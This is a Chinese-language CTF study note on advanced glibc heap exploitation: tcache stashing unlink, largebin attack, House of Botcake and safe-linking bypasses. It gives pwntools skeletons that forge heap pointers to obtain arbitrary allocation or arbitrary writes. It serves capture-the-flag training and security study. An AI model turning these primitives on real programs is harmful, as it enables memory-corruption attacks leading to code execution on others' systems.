---
title: CTF Pwn - glibc 堆利用进阶：tcache 与 largebin 高级技巧
categories:
  - pwn
topics:
  - tcache stashing unlink
  - largebin attack
  - house of botcake
  - overlapping chunks
  - safe-linking bypass
  - glibc 2.42 tcache
signals:
  - 堆题需要任意地址分配
  - 只能改 fd/bk 指针
  - tcache 已满但 smallbin 有块
  - largebin 里有 chunk
  - glibc 2.31/2.35/2.42
load_when: 题目需要从堆溢出/UAF 升级为任意地址写或重叠块，而 pwn-heap-glibc.md 的基础手法（tcache dup、unsorted bin）不够时使用。
---

# CTF Pwn - glibc 堆利用进阶：tcache 与 largebin 高级技巧

> **适用版本**: glibc 2.27 – 2.42（2.42 的 tcache 扩展单独标注）
> **最后更新**: 2026-11-29
> **覆盖**: tcache stashing unlink、largebin attack、House of Botcake、重叠块构造、safe-linking 下的指针伪造、2.42 tcache 大块变化
> **参考**: how2heap、glibc malloc.c、tcache stashing unlink 分析文章

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 已有 UAF 或堆溢出，但只能改 `fd`/`bk`/`size` 中的一个字段。
- tcache 对应 size 已满，无法直接 tcache poisoning。
- 题目给了 `calloc`、`malloc` 后未初始化的读，或 `free` 后仍可 `edit`。
- 目标写地址在 libc（`_IO_list_all`、`__exit_funcs`）或栈（`environ`），需要“分配到任意地址”。

### 5 分钟检查清单

```bash
# 1. 确认版本
./libc.so.6 2>/dev/null; strings ./libc.so.6 | grep -m1 "GNU C Library"

# 2. 列出所有堆操作与 size 范围
#    tcache 最大 0x410（2.27-2.41 默认），2.42 可 opt-in 到 4 MiB

# 3. 看是否用了 calloc（绕过 tcache 的常见手段）
objdump -d ./chall | grep -E "calloc@plt|malloc@plt|free@plt"

# 4. 看是否有 edit-after-free、double free、off-by-one
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| tcache 满了，但 smallbin 还有块 | 试 tcache stashing unlink |
| largebin 中有两个块，能改 `bk`/`bk_nextsize` | largebin attack，目标写堆地址 |
| 同一 chunk 可被 free 两次，且中间有 malloc | House of Botcake 重叠块 |
| 只能改单个指针且开了 safe-linking | 先泄露 heap 地址，或利用“已存在的合法指针”做部分覆盖 |
| glibc 2.42 且程序设了 `GLIBC_TUNABLES` | 大块也会进 tcache，注意 size 边界 |

## 核心知识点

### 1. tcache 与 smallbin 的交互

`_int_malloc` 在 smallbin 命中后，如果 tcache 未满，会把 smallbin 中剩余的 chunk “stash” 进 tcache：

```c
#if USE_TCACHE
  if (tcache != NULL && tc_idx < mp_.tcache_bins) {
      if (tcache->counts[tc_idx] < mp_.tcache_count) {
          /* 把 bin 里剩余的 chunk 逐个放进 tcache */
          while (bck->bk != bck) {
              victim = bck->bk;
              /* unlink 检查与 tcache_put */
          }
      }
  }
#endif
```

利用点：`bck->bk` 被篡改后，循环会把“目标地址”当成 chunk 放进 tcache，下一次同 size 的 malloc 就能返回目标地址。约束随版本变化较大，务必按目标 libc 反汇编确认：

- 对应 size 的 tcache 不能已满（`counts < tcache_count`，默认 7）。
- smallbin 的链表要能被“走通”，通常至少两个真实 chunk。
- 2.30+ 的 unlink 检查更严，`victim->bk` 必须仍指向 bin。

### 2. largebin attack

目标：把堆地址写到任意地址（常见 `_IO_list_all`、`__exit_funcs`、`global_max_fast`）。

原理：largebin 插入时，会维护 `fd_nextsize`/`bk_nextsize` 链：

```c
/* 简化 */
fwd->bk_nextsize = victim;
victim->bk_nextsize = bck;
bck->bk_nextsize = victim;
```

若把 `fwd->bk_nextsize` 改成 `target - 0x20`，则 `victim` 的地址会被写到 `target`。

2.30+ 的布置要点：

- 需要两个 largebin chunk（一大一小），先插入大的，再插入小的。
- 同时伪造 `bk` 与 `bk_nextsize`；`bk` 用于通过 unlink 检查，`bk_nextsize` 用于写入。
- `victim->size` 必须落在 largebin 范围内，且 `size & 0x3f` 等标志位正确。

2.42 之后 upstream master 对 largebin 又有加固（见 how2heap issue #204），比赛仍以题给 libc 为准；若 `large_bin_attack` 在本地跑不通，先确认 libc 是否为 master/2.43+。

### 3. House of Botcake

思路：让同一个 chunk 同时出现在 tcache 和 unsorted bin，从而获得重叠块。典型布局（how2heap `house_of_botcake.c`）：

1. 申请 7 个同 size chunk 填满 tcache。
2. 申请相邻的 `a`、`b`（`b` 紧跟 `a`），再留一个隔离块。
3. 释放 7 个 tcache 块，保持 tcache 满。
4. `free(a)` 进 unsorted；`free(b)` 时因 `a` 已释放，向后合并成一个大块，仍以 `a` 为起点。
5. 从 unsorted 切出原 size 的块（拿到 `a`），剩余部分覆盖 `b`。
6. 再次 `free(a)`（此时 `a` 不在 tcache 中，且 tcache 已满），把 `a` 放进 tcache；于是 `a` 同时是 tcache 项和 unsorted 的一部分。
7. 后续 malloc 两次同 size，得到指向同一地址的两个 chunk（overlapping）。

得到重叠后可以：

- 改一个 chunk 的 `size`，制造更大的溢出范围。
- 改写相邻 chunk 的 `fd`，做任意分配。
- 直接在重叠块上伪造 FILE（见 `pwn-io-file-fsop.md`）。

### 4. safe-linking 下的指针伪造

2.32+ 对 tcache/fastbin 的 `fd` 做 `PROTECT_PTR(pos, ptr) = (pos >> 12) ^ ptr`。

三种常用解法：

- 泄露 heap 地址：有了 heap base，就能算出任意目标编码。
- 部分覆盖：只改 `fd` 低 12 位，利用“目标与当前 chunk 同页”或“已知页内偏移”。
- 利用已有合法指针：不伪造，直接把已释放块链接到目标 chunk（要求目标可写且对齐）。

```python
# tcache fd 编码
def protect(pos, ptr):
    return (pos >> 12) ^ ptr

def reveal(pos, enc):
    return (pos >> 12) ^ enc
```

### 5. glibc 2.42 的 tcache 变化

2.42 起 tcache 支持更大的块，但需要显式 tunable：

```bash
GLIBC_TUNABLES=glibc.malloc.tcache_max=65536 ./chall
```

- 最大可设 4,194,304 字节（4 MiB）。
- 分配器定义 64 个小 bin，并新增 12 个大 bin。
- 每个 bin 的缓存数量上限仍是 7（默认）。
- 升级 libc 本身不会自动启用大块缓存；比赛若没设 tunable，行为与 2.41 接近。

对利用的影响：若目标进程设了 `glibc.malloc.tcache_max`，原本直接进 unsorted/smallbin 的大块可能先被 tcache 截获，导致 unsorted bin 泄露失败、largebin 布局变化。先 `grep GLIBC_TUNABLES` 看启动脚本。

### 6. 其他可组合的“高级块”

- **unsorted bin attack**：2.29+ 已加入 `bck->fd = unsorted_chunks(av)` 检查，基本失效；不要照搬老文章。
- **House of Orange**：2.24+ 受 vtable 校验限制，通常要改造成使用 `_IO_wfile_jumps` 的版本。
- **House of Spirit**：在栈/堆上伪造 chunk 再 free，适合有任意写但无堆布局的题。
- **House of Einherjar**：off-by-null 清 `PREV_INUSE`，向后合并，2.29+ 需伪造 `prev_size` 与 `fd/bk` 通过检查。
- **House of Force**：2.29+ 顶部块 `size` 检查加严，只有极老版本可用。
- **`_int_free` 的 size 检查**：`chunksize` 必须对齐、`size > av->system_mem` 等，伪造 size 时逐条核对。

## 攻击链与解题流程

### Step 1：确定“缺什么”

| 已有原语 | 缺 | 首选 |
| --- | --- | --- |
| UAF + edit | 任意分配 | tcache poisoning / stashing unlink |
| 堆溢出 1 字节 | 泄露 | off-by-null 合并 + unsorted 泄露 |
| 两个 largebin 块 + 改指针 | 任意写 | largebin attack |
| double free | 重叠块 | House of Botcake |
| 任意写 8 字节 | 代码执行 | FSOP（见另一篇） |

### Step 2：先做泄露

- unsorted bin：free 一个不属于 tcache 的块，读 `fd`/`bk` 得 `main_arena` 附近地址。
- largebin：读 `fd_nextsize` 得堆地址。
- stdout：直接改 `_IO_2_1_stdout_` 泄露 libc。
- 若开了 safe-linking 且没有 heap 泄露，先用“部分覆盖”策略，不要硬编堆地址。

### Step 3：构造目标地址分配

tcache stashing unlink 的通用骨架：

```python
# 假设：smallbin 中已有两个同 size 块 A、B；tcache 未满
# 篡改 B->bk 指向 target-0x10（具体偏移按版本核对）
edit(B, p64(target - 0x10))
# 触发一次同 size malloc，让 _int_malloc 走 smallbin + stashing
malloc(size)
# 此时 target 进入 tcache，再 malloc 一次返回 target
p = malloc(size)
```

largebin attack 的骨架：

```python
# p1 较大，p2 较小，先 free p1 再 free p2，使二者进入 largebin
free(p1); free(p2)
# 篡改 p1->bk_nextsize 指向 target-0x20
edit(p1, p64(0) + p64(target - 0x20))
# 再 free 一个更大的块，触发插入
free(p3)
# target 处被写入 p1 的地址（堆地址）
```

House of Botcake 的骨架：

```python
# 填满 tcache
for i in range(7): free(tcache_chunk[i])
free(a)          # unsorted
free(b)          # 与 a 合并
malloc(size)     # 切回 a
free(a)          # a 进入 tcache，同时仍在 unsorted 残余中
# 后续两次 malloc 得到重叠块
```

### Step 4：把原语升级为执行

- 任意地址分配 → 写 `_IO_list_all` / `__exit_funcs` / `environ` / 返回地址。
- 重叠块 → 改相邻块的 `size`，扩大溢出；或直接伪造 FILE。
- 堆地址写 → 构造 fake vtable、fake wide_data。

### Step 5：验证

- 在 `_int_malloc`、`_int_free`、`tcache_put`、`unlink_chunk` 下断点，确认走了预期分支。
- 用 `vis_heap_chunks`、`bins`、`tcachebins` 观察链表。

## 常见变体与绕过

- **tcache 满导致 stashing 不触发**：先 `malloc` 一次腾出 tcache 槽位，再触发 smallbin 分配。
- **`calloc` 绕过 tcache**：`calloc` 不走 tcache，但仍会触发 smallbin/largebin 的 stash/插入逻辑。
- **safe-linking 挡住 fd 伪造**：改打 `bk`（unsorted/largebin 不编码），或先泄露 heap。
- **2.42 大块 tcache**：大块先进 tcache，unsorted 泄露需要更大的 size 或先填满 tcache。
- **`MALLOC_PERTURB_` / `MALLOC_CHECK_`**：本地环境变量会改变 free 行为，远程一般没有，测试时去掉。
- **glibc master 加固**：`large_bin_attack`、`fastbin_reverse_into_tcache` 在 master 已失效，先确认版本再套脚本。

## 工具与脚本模板

### 泄露与编码

```python
from pwn import *
context.log_level = "debug"

def add(idx, size, data=b""):
    io.sendlineafter(b"> ", b"1")
    io.sendlineafter(b"idx: ", str(idx).encode())
    io.sendlineafter(b"size: ", str(size).encode())
    if data:
        io.sendafter(b"data: ", data)

def free(idx):
    io.sendlineafter(b"> ", b"2")
    io.sendlineafter(b"idx: ", str(idx).encode())

def show(idx):
    io.sendlineafter(b"> ", b"3")
    io.sendlineafter(b"idx: ", str(idx).encode())
    return io.recvline()

def edit(idx, data):
    io.sendlineafter(b"> ", b"4")
    io.sendlineafter(b"idx: ", str(idx).encode())
    io.sendafter(b"data: ", data)
```

### 观察堆状态

```gdb
set $idx = 0
vis_heap_chunks 20
bins
tcachebins
p main_arena
x/8gx &main_arena
```

### 版本指纹

```bash
strings -a libc.so.6 | grep -E "^GNU C Library|release version"
readelf -n libc.so.6 | grep -A2 "ABI"
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 把 unsorted bin attack 当 2.31 可用 | `malloc(): corrupted unsorted chunks` | 2.29+ 改用 largebin / tcache 路线 |
| stashing 前提记错 | 目标地址没进 tcache | 按 libc 反汇编确认 `counts < tcache_count` 与 bin 状态 |
| largebin 只改 `bk` 没改 `bk_nextsize` | 崩溃在 `unlink_chunk` | 两个指针都伪造 |
| Botcake 步骤少一次 free | 没有重叠 | 严格按 7 + 2 布局 |
| safe-linking 下硬编 heap 地址 | `free(): invalid pointer` | 先泄露或部分覆盖 |
| 2.42 设了 tunable 仍按老布局 | 大块泄露失败 | 检查 `GLIBC_TUNABLES` |

## 进阶方向

- tcache key 绕过：2.29+ 的 `e->key` 防止 double free，配合 UAF 改 key。
- `_int_malloc` 的 `binmap` 与 `unsorted_chunks` 交互，构造“无 house”的通用任意分配。
- 结合 `setcontext` 的堆 SROP：重叠块 → 改 `__free_hook`（≤2.33）或 `_IO_wfile_jumps`（≥2.34）。
- 分析 2.43+ 上游补丁，理解 largebin 加固后的替代写原语。
- 将堆布局与 seccomp 结合：先 ROP 做 ORW，再用堆上的 `setcontext` 迁移。

## 参考来源

- [how2heap](https://github.com/shellphish/how2heap) — 访问于 2026-11-29
- [how2heap issue #204：master 上 largebin attack 与 fastbin reverse 失效](https://github.com/shellphish/how2heap/issues/204) — 访问于 2026-11-29
- [TCache Stashing Unlink 分析](https://theb4tmite.github.io/posts/tcache-stashing-unlink/) — 访问于 2026-11-29
- [glibc malloc.c](https://sourceware.org/git/?p=glibc.git;a=blob;f=malloc/malloc.c) — 访问于 2026-11-29
- [glibc 2.42 release announcement](https://sourceware.org/pipermail/libc-announce/2025/000048.html) — 访问于 2026-11-29
- [glibc 2.42 larger tcache 分析](https://jamesainslie.dev/blog/glibc-242-large-tcache-allocations) — 访问于 2026-11-29
- [malloc internals changelog](https://qudah.dev/blog/malloc-history/) — 访问于 2026-11-29
- [libc.rip](https://libc.rip/) — 访问于 2026-11-29
